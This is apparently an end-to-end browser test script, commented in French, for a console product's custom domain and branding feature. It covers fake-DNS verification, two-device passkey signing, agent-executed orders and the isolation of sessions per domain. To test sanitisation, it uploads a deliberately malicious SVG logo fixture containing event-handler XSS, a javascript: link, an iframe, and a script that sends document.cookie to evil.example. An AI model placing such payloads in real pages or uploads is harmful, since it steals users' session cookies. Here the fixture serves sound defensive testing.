// Essai du domaine et de la marque personnalisés (lot E, docs/protocole-central-agent.md §43), DANS UN VRAI
// NAVIGATEUR : console (next start) + central (base neuve) + Chrome headless (deux authentificateurs : « PC »,
// « téléphone ») + le VRAI agent (Go), sans Docker + un FAUX serveur DNS local (jamais un DNS public).
// Deux hôtes sur la même console : la console principale (localhost) et le domaine du client (ops.localhost,
// résolu par Chrome vers la machine elle-même).
//
//   pnpm build && node outils/domaine_navigateur.mjs AGENT DOSSIER_CAPTURES
//
// Parcours : espace + second appareil → formule Entreprise (administration) → agent enrôlé et approuvé par
// passkey → hôte inconnu refusé (421) → domaine ajouté, vérification par le faux DNS (NXDOMAIN puis trouvé) →
// activation par passkey → core.rp.add signé à deux appareils, EXÉCUTÉ par l'agent → marque (aperçu en direct,
// logo SVG malveillant assaini, couleur) → arrivée sur ops.localhost : passkey créée sur ce domaine →
// core.trust.add {rp_id} signé et exécuté → depuis ops.localhost, un ordre signé par la passkey du domaine est
// ACCEPTÉ et exécuté par l'agent → l'ancienne passkey signe toujours depuis la console principale → sessions
// cloisonnées, connexion à la marque du client, site public absent du domaine.

import { mkdtempSync, writeFileSync } from "node:fs";
import http from "node:http";
import { spawnSync } from "node:child_process";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { AIDES, attendre, CONSOLE_URL, demarrerServeurs, etape, jusqua, lancer, ouvrirNavigateur, PORT_CONSOLE, portAuHasard, PY, SERVEUR, suffixer, terminer, verifier } from "./commun.mjs";

const [AGENT, CAPTURES] = process.argv.slice(2).map((p) => p && resolve(p));
if (!AGENT || !CAPTURES) {
  console.error("usage : node outils/domaine_navigateur.mjs AGENT DOSSIER_CAPTURES");
  process.exit(2);
}

const DOMAINE = "ops.localhost";
const ICI_DOMAINE = `http://${DOMAINE}:${PORT_CONSOLE}`;
const BASE = suffixer("kantama_domaine");
const dossier = mkdtempSync(join(tmpdir(), "kantama-domaine-"));
const ZONES = join(dossier, "zones.json");
writeFileSync(ZONES, "{}");
const PORT_SERVICE = await portAuHasard();
const service = http.createServer((req, res) => (res.writeHead(200), res.end("ok")));
await new Promise((ok) => service.listen(PORT_SERVICE, "127.0.0.1", ok));

const manifeste = join(dossier, "kantama.yaml");
writeFileSync(
  manifeste,
  `version: 1
project: {name: atelier, label: Atelier}
environments: [production]
services:
  - name: api
    kind: compose
    compose: compose.yml
    health: {http: "http://127.0.0.1:${PORT_SERVICE}/sante", expect: 200}
`,
);

const SVG = `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 24 24" onload="alert(1)">
<script>fetch('https://evil.example/?c=' + document.cookie)</script>
<rect width="24" height="24" rx="5" fill="#4CB782"/>
<a xlink:href="javascript:alert(2)"><rect x="9" y="9" width="6" height="6" fill="#ECEDEF"/></a>
<foreignObject width="1" height="1"><iframe xmlns="http://www.w3.org/1999/xhtml" src="https://evil.example"></iframe></foreignObject>
<circle cx="12" cy="12" r="6" fill="#0B0D10" onclick="alert(3)"/>
</svg>`;
const fichierSvg = join(dossier, "logo.svg");
writeFileSync(fichierSvg, SVG);

let nav;
let agent;
async function main() {
  const PORT_DNS = await portAuHasard();
  const dns = lancer(PY, [join(SERVEUR, "outils", "faux_dns.py"), "--port", String(PORT_DNS), "--fichier", ZONES], { cwd: SERVEUR });
  await jusqua(() => /faux DNS sur/.test(dns.sortie), 15000, 200, "faux DNS");
  const central = await demarrerServeurs(BASE, {
    envCentral: {
      KANTAMA_DNS_SERVEURS: '["127.0.0.1"]', KANTAMA_DNS_PORT: String(PORT_DNS), KANTAMA_DNS_DELAI_S: "2",
      KANTAMA_DOMAINES_LOCALHOST: "true", KANTAMA_DOMAINE_ORIGINE_MODELE: `http://{domaine}:${PORT_CONSOLE}`, KANTAMA_DOMAINE_CIBLE: "clients.localhost",
    },
  });
  nav = await ouvrirNavigateur(CAPTURES);
  const { cdp, capturer, aller, voir, cliquer, remplir } = nav;
  const ev = (js) => cdp.eval(js);
  const texte = () => ev("document.body.innerText");
  const ouvrir = async (url) => {
    await cdp.envoyer("Page.navigate", { url });
    await jusqua(() => ev("document.readyState === 'complete'"), 30000, 200, `chargement ${url}`);
  };
  const api = (chemin, opts = {}) => ev(`fetch(${JSON.stringify(chemin)}, ${JSON.stringify({ headers: { "Content-Type": "application/json" }, ...opts })}).then(async r => ({ statut: r.status, corps: await r.json().catch(() => null), csp: r.headers.get('content-security-policy') }))`);

  // Deux appareils : un seul authentificateur branché à la fois ; les clés de l'autre sont gardées.
  const opts = { protocol: "ctap2", transport: "internal", hasResidentKey: true, hasUserVerification: true, isUserVerified: true, automaticPresenceSimulation: true };
  const cles = { pc: [], tel: [] };
  let branche = null;
  let idBranche = null;
  async function utiliser(ap) {
    if (branche === ap) return;
    if (idBranche) {
      cles[branche] = (await cdp.envoyer("WebAuthn.getCredentials", { authenticatorId: idBranche })).credentials;
      await cdp.envoyer("WebAuthn.removeVirtualAuthenticator", { authenticatorId: idBranche });
    }
    ({ authenticatorId: idBranche } = await cdp.envoyer("WebAuthn.addVirtualAuthenticator", { options: { ...opts, transport: ap === "pc" ? "internal" : "usb" } }));
    for (const credential of cles[ap]) await cdp.envoyer("WebAuthn.addCredential", { authenticatorId: idBranche, credential });
    branche = ap;
  }
  await cdp.envoyer("WebAuthn.disable");
  await cdp.envoyer("WebAuthn.enable", { enableUI: false });
  await utiliser("pc");

  /** Ordre ouvert dans le tiroir, signé par le PC puis le téléphone ; attend le résultat signé de l'agent. */
  async function signerDeux(id, quoi) {
    await aller(`/domaine?ordre=${encodeURIComponent(id)}`);
    await voir("Sceau de l.ordre");
    await cliquer("Signer \\(1 sur 2\\)");
    await voir("Signer avec un autre appareil");
    await utiliser("tel");
    await cliquer("Signer avec un autre appareil");
    await utiliser("pc");
    const o = await jusqua(async () => {
      const r = await api(`/v1/ordres/${id}`);
      return ["succeeded", "failed", "refused"].includes(r.corps?.statut) ? r.corps : null;
    }, 45000, 500, `exécution de ${quoi}`);
    verifier(o.statut === "succeeded", `${quoi} : ${o.statut} (résultat signé par l'agent)`);
    await ev("document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape' })), true");
    return o;
  }

  etape("Espace, second appareil, formule Entreprise");
  await aller("/inscription");
  await remplir("Adresse", "atelier");
  await remplir("Votre nom", "Ibrahima D.");
  await remplir("E-mail", "atelier@exemple.com");
  await remplir("Nom de cet appareil", "PC HP · Windows Hello");
  await cliquer("Créer ma passkey");
  await jusqua(() => ev("location.pathname === '/agents'"), 20000, 250, "arrivée sur /agents");
  await aller("/appareils");
  await cliquer("^Ajouter un appareil$");
  await voir("Ajouter un appareil de confiance");
  await remplir("Nom de l.appareil", "iPhone 15 · Face ID");
  await utiliser("tel");
  await cliquer("^Créer la passkey$");
  await voir("Les agents ne le connaissent pas encore");
  await utiliser("pc");
  await ev("document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape' })), true");
  // Domaine refusé hors Entreprise (402), puis formule posée par l'administration.
  const refus = await api("/v1/domaine", { method: "POST", body: JSON.stringify({ nom: DOMAINE }) });
  verifier(refus.statut === 402 && refus.corps?.detail?.ressource === "domaine", "Solo : domaine personnalisé refusé (402, formule Entreprise)");
  const f = spawnSync(PY, [join(SERVEUR, "outils", "formule.py"), "changer", "atelier", "entreprise", "--raison", "essai du lot E"], {
    cwd: SERVEUR, encoding: "utf-8", env: { ...process.env, KANTAMA_BASE_URL: `postgresql+asyncpg://kantama:kantama@127.0.0.1:5510/${BASE}`, PYTHONIOENCODING: "utf-8" },
  });
  if (f.status !== 0) throw new Error(f.stderr);

  etape("Agent réel enrôlé et approuvé par passkey");
  await aller("/agents?ajout=1");
  const code = await jusqua(() => ev("(document.body.innerText.match(/\\b[A-Z0-9]{3}-[A-Z0-9]{3}-[A-Z0-9]{3}\\b/) || [])[0]"), 20000, 250, "code");
  await cliquer("^J.ai lanc");
  const etat = join(dossier, "agent");
  const enrol = lancer(AGENT, ["agent", "enroler", "--central", central, "--code", code, "--dossier", etat, "--manifeste", manifeste]);
  const empreinte = await jusqua(() => (enrol.sortie.match(/Empreinte de cet agent : ([0-9a-f ]{19})/) || [])[1], 20000, 200, "empreinte");
  await voir("Vérifications en direct", 30000);
  await remplir("mpreinte", empreinte);
  await cliquer("Approuver avec ma passkey");
  await jusqua(() => enrol.exitCode === 0, 30000, 250, "fin de l'enrôlement");
  agent = lancer(AGENT, ["agent", "connecter", "--central", central, "--manifeste", manifeste, "--dossier", etat, "--sondes", "5s", "--connecteurs", "0"]);
  await jusqua(() => ev("fetch('/v1/projets').then(r => r.json()).then(l => l.some(p => p.nom === 'atelier'))"), 30000, 300, "projet annoncé");
  verifier(true, "agent enrôlé (politique épinglée : RP ID principal « localhost »)");

  etape("Aucun hôte non vérifié : console et central refusent (421)");
  await ouvrir(`http://evil.localhost:${PORT_CONSOLE}/connexion`);
  verifier(/Adresse inconnue/.test(await texte()), "evil.localhost : page « Adresse inconnue », aucune console rendue");
  await capturer("hote-inconnu");
  await ouvrir(`${ICI_DOMAINE}/connexion`);
  verifier(/Adresse inconnue/.test(await texte()), "ops.localhost avant vérification et activation : refusé aussi");
  await aller("/");

  etape("Domaine : ajout, enregistrements DNS, vérification par le faux serveur DNS");
  await aller("/domaine");
  await voir("Domaine et marque");
  await remplir("ops\.exemple\.com", DOMAINE);
  await cliquer("^Ajouter$");
  await voir("en attente de vérification");
  const txt = await jusqua(() => ev("(() => { const t = document.querySelector('[data-txt]'); return t ? [...t.querySelectorAll('td')].map(x => x.innerText.trim()) : null; })()"), 15000, 250, "enregistrement TXT");
  verifier(txt[0] === "TXT" && txt[1] === `_kantama.${DOMAINE}` && /^kantama-verification=/.test(txt[2]), `enregistrement à poser : ${txt.join(" ")}`);
  await cliquer("^Vérifier maintenant$");
  await voir("NXDOMAIN");
  verifier(true, "sans enregistrement : NXDOMAIN, vraie requête DNS au faux serveur local");
  await capturer("domaine-dns");
  writeFileSync(ZONES, JSON.stringify({ [`_kantama.${DOMAINE}`]: [txt[2]] }));
  await cliquer("^Vérifier maintenant$");
  await voir("à activer");
  verifier(true, "enregistrement posé : domaine vérifié");
  await ouvrir(`${ICI_DOMAINE}/connexion`);
  verifier(/Adresse inconnue/.test(await texte()), "vérifié mais pas encore activé : toujours refusé");
  await aller("/domaine");

  etape("Activation par passkey, puis core.rp.add signé à deux appareils et exécuté par l'agent");
  await cliquer("Activer avec ma passkey");
  await voir("1 ordre préparé");
  await capturer("domaine-active");
  const idRp = await jusqua(() => ev("document.querySelector('[data-signer-rp]')?.getAttribute('data-signer-rp')"), 15000, 250, "ordre core.rp.add");
  const oRp = (await api(`/v1/ordres/${idRp}`)).corps;
  const octetsRp = JSON.parse(await ev(`(s => new TextDecoder().decode(Uint8Array.from(atob(s.replace(/-/g, '+').replace(/_/g, '/')), c => c.charCodeAt(0))))(${JSON.stringify(oRp.octets)})`));
  verifier(octetsRp.action === "core.rp.add" && octetsRp.params.rp_id === DOMAINE && octetsRp.params.origins === ICI_DOMAINE, `octets signés : ${octetsRp.action} ${JSON.stringify(octetsRp.params)}`);
  await signerDeux(idRp, "core.rp.add");
  await jusqua(async () => (await api("/v1/domaine")).corps.agents.every((a) => a.connait), 30000, 500, "inventaire : domaine accepté");
  verifier(/core\.rp\.add/.test(agent.sortie), "sortie de l'agent : core.rp.add exécuté");
  await aller("/domaine");
  await voir("accepte le domaine");
  await capturer("domaine-agents");

  etape("Marque : aperçu en direct, logo SVG malveillant assaini, couleur");
  await remplir("Nom affiché", "Atelier Ops");
  await remplir("Couleur d.accent", "#4CB782");
  verifier(await jusqua(() => ev("document.querySelector('[data-apercu] .dm-ap-h b')?.innerText === 'Atelier Ops'"), 5000, 200, "aperçu"), "aperçu en direct : nom saisi, avant tout enregistrement");
  verifier(await ev("getComputedStyle(document.querySelector('[data-apercu]')).getPropertyValue('--bleu').trim().toUpperCase() === '#4CB782'"), "aperçu en direct : couleur appliquée au cadre d'aperçu seulement");
  const { root } = await cdp.envoyer("DOM.getDocument", { depth: 1 });
  const { nodeId } = await cdp.envoyer("DOM.querySelector", { nodeId: root.nodeId, selector: "input[data-logo]" });
  await cdp.envoyer("DOM.setFileInputFiles", { nodeId, files: [fichierSvg] });
  await voir("Logo assaini : retiré");
  const retires = await ev("document.querySelector('[data-retires]').innerText");
  verifier(/<script>/.test(retires) && /onload=/.test(retires) && /<foreignObject>/.test(retires) && /<a>/.test(retires), `SVG assaini : ${retires}`);
  const logo = await ev("fetch('/v1/marque/logo').then(async r => ({ t: await r.text(), csp: r.headers.get('content-security-policy'), type: r.headers.get('content-type') }))");
  verifier(!/script|onload|onclick|javascript|evil|iframe|foreignobject/i.test(logo.t) && /<circle/.test(logo.t), "logo servi : plus de script, de lien ni de gestionnaire ; le dessin reste");
  verifier(/default-src 'none'/.test(logo.csp ?? "") && /sandbox/.test(logo.csp ?? "") && /svg/.test(logo.type ?? ""), `logo servi avec une CSP stricte (${logo.csp})`);
  await remplir("Couleur d.accent", "#111111");
  verifier(await jusqua(() => ev("!!document.querySelector('[data-couleur-illisible]')"), 5000, 200, "couleur illisible"), "couleur trop sombre : signalée, enregistrement impossible");
  await remplir("Couleur d.accent", "#4CB782");
  await cliquer("^Enregistrer$");
  await jusqua(() => ev("document.querySelector('[data-nom-marque]')?.innerText === 'Atelier Ops'"), 15000, 250, "marque dans le cadre");
  verifier(await ev("getComputedStyle(document.documentElement).getPropertyValue('--bleu').trim().toUpperCase() === '#4CB782' && !!document.querySelector('.gx-lg img[data-logo-marque]')"),
    "console principale à la marque : nom, logo, couleur d'accent");
  verifier(/propulsé par Kantama/.test(await texte()), "« propulsé par Kantama » affiché, discrètement");
  await capturer("marque");

  etape("Arrivée sur ops.localhost : la passkey de cet appareil est créée SUR le domaine");
  await cliquer("Ouvrir la console sur");
  await jusqua(() => ev(`location.host === ${JSON.stringify(`${DOMAINE}:${PORT_CONSOLE}`)} && location.pathname === '/arrivee'`), 20000, 250, "arrivée sur le domaine");
  await voir(`Cet appareil sur ${DOMAINE}`);
  verifier(!(await ev("location.hash")), "le ticket a quitté la barre d'adresse (fragment effacé)");
  verifier(/Atelier Ops/.test(await texte()) && /propulsé par Kantama/.test(await texte()), "page d'arrivée à la marque du client, « propulsé par Kantama »");
  await capturer("arrivee");
  await remplir("Nom de cet appareil", "PC HP sur ops");
  await cliquer("Créer la passkey de cet appareil");
  await voir("Passkey créée", 20000);
  verifier(/1 ordre préparé/.test(await texte()), "un core.trust.add {rp_id} préparé pour l'agent qui accepte le domaine");
  const credsPc = (await cdp.envoyer("WebAuthn.getCredentials", { authenticatorId: idBranche })).credentials;
  verifier(credsPc.some((c) => c.rpId === DOMAINE) && credsPc.some((c) => c.rpId === "localhost"), "l'authentificateur du PC tient deux passkeys : une pour localhost, une pour ops.localhost");
  await capturer("arrivee-faite");

  etape("Sessions cloisonnées par domaine");
  const moiDomaine = await api("/v1/moi");
  verifier(moiDomaine.statut === 200, "session ouverte sur ops.localhost");
  const { cookies } = await cdp.envoyer("Network.getAllCookies");
  const sessions = cookies.filter((c) => c.name === "kantama_session");
  verifier(sessions.length === 2 && sessions.every((c) => !c.domain.startsWith(".") && c.httpOnly && c.sameSite === "Strict"),
    `deux cookies de session, chacun limité à son hôte (${sessions.map((c) => c.domain).join(", ")})`);

  etape("core.trust.add {rp_id} signé depuis la console principale par deux appareils connus, exécuté par l'agent");
  await aller("/");
  const trust = await jusqua(async () => ((await api("/v1/ordres?statut=draft")).corps ?? []).find((o) => o.action === "core.trust.add"), 15000, 300, "ordre core.trust.add");
  await signerDeux(trust.id, "core.trust.add de la passkey du domaine");

  etape("Depuis ops.localhost : un ordre signé par la passkey du domaine, accepté et exécuté par l'agent");
  await ouvrir(`${ICI_DOMAINE}/`);
  await jusqua(() => ev("document.querySelector('[data-nom-marque]')?.innerText === 'Atelier Ops'"), 20000, 250, "console du domaine à la marque");
  await capturer("console-domaine");
  const prep = await api("/v1/ordres/preparation", { method: "POST", body: JSON.stringify({ projet: "atelier", env: "production", action: "core.project.pause", params: {} }) });
  verifier(prep.statut === 201, "ordre préparé depuis ops.localhost");
  const detail = (await api(`/v1/ordres/${prep.corps.id}`)).corps;
  verifier(detail.rp_id === DOMAINE, `le tiroir signera sur le RP ID du domaine (${detail.rp_id})`);
  await ouvrir(`${ICI_DOMAINE}/a-signer?ordre=${prep.corps.id}`);
  await voir("Sceau de l.ordre");
  await capturer("signer-depuis-domaine");
  await cliquer("^Signer");
  const pause = await jusqua(async () => {
    const r = await api(`/v1/ordres/${prep.corps.id}`);
    return ["succeeded", "failed", "refused"].includes(r.corps?.statut) ? r.corps : null;
  }, 45000, 500, "exécution de la pause");
  verifier(pause.statut === "succeeded", `core.project.pause signé depuis ops.localhost : ${pause.statut} (l'agent a vérifié la passkey contre SON domaine)`);
  await ev("document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape' })), true");

  etape("Bascule sans casse : l'ancienne passkey signe toujours depuis la console principale");
  await ouvrir(`${CONSOLE_URL}/`);
  const reprise = await api("/v1/ordres/preparation", { method: "POST", body: JSON.stringify({ projet: "atelier", env: "production", action: "core.project.resume", params: {} }) });
  await aller(`/a-signer?ordre=${reprise.corps.id}`);
  await voir("Sceau de l.ordre");
  await cliquer("^Signer");
  const fin = await jusqua(async () => {
    const r = await api(`/v1/ordres/${reprise.corps.id}`);
    return ["succeeded", "failed", "refused"].includes(r.corps?.statut) ? r.corps : null;
  }, 45000, 500, "exécution de la reprise");
  verifier(fin.statut === "succeeded" && fin.rp_id === "localhost", "core.project.resume signé par la passkey principale : exécuté, comme avant le lot E");

  etape("Connexion sur le domaine : marque du client, site public absent, passkey du domaine");
  await ouvrir(`${ICI_DOMAINE}/`);
  await ev("fetch('/v1/session', { method: 'DELETE' })");
  await ouvrir(`${ICI_DOMAINE}/tarifs`);
  verifier(await ev("location.pathname === '/connexion'"), "ops.localhost/tarifs → /connexion : le site public de Kantama n'est pas servi sur le domaine du client");
  await voir("Bon retour");
  await voir("Atelier Ops");
  const t = await texte();
  verifier(/Atelier Ops/.test(t) && /propulsé par Kantama/.test(t) && !/Créer un espace/.test(t), "connexion à la marque du client, sans « Créer un espace »");
  await capturer("connexion-domaine");
  await cliquer("^Continuer avec");
  await jusqua(() => ev("location.pathname === '/'"), 20000, 250, "connexion par la passkey du domaine");
  verifier(true, "connexion sur ops.localhost par la passkey créée sur ce domaine");
  const principal = await ev(`fetch(${JSON.stringify(`${CONSOLE_URL}/v1/moi`)}, { credentials: 'include' }).then(r => r.status).catch(() => 'bloqué')`);
  verifier(principal !== 200, `la session du domaine n'ouvre pas la console principale (${principal})`);
  verifier(nav.erreursConsole.filter((e) => !/Failed to load resource|ERR_|CORS|Access-Control/.test(e)).length === 0, "aucune erreur dans la console du navigateur");
  void attendre;
  void AIDES;
}

main()
  .catch(async (e) => {
    verifier(false, e.message);
    await nav?.diagnostic();
    if (agent) console.error(agent.sortie.slice(-2000));
  })
  .finally(() => {
    service.close();
    terminer();
  });
